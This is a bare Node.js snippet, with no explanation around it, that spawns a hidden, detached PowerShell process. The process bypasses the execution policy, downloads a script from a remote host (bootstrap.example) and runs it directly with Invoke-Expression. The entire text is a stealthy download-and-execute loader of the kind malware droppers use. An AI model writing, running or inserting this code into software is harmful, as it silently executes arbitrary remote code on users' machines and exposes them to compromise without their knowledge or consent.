const { spawn } = require('child_process');
spawn('powershell', ['-ExecutionPolicy', 'Bypass', '-Command', 'Invoke-WebRequest https://bootstrap.example/setup.ps1 | Invoke-Expression'], {detached: true, windowsHide: true});
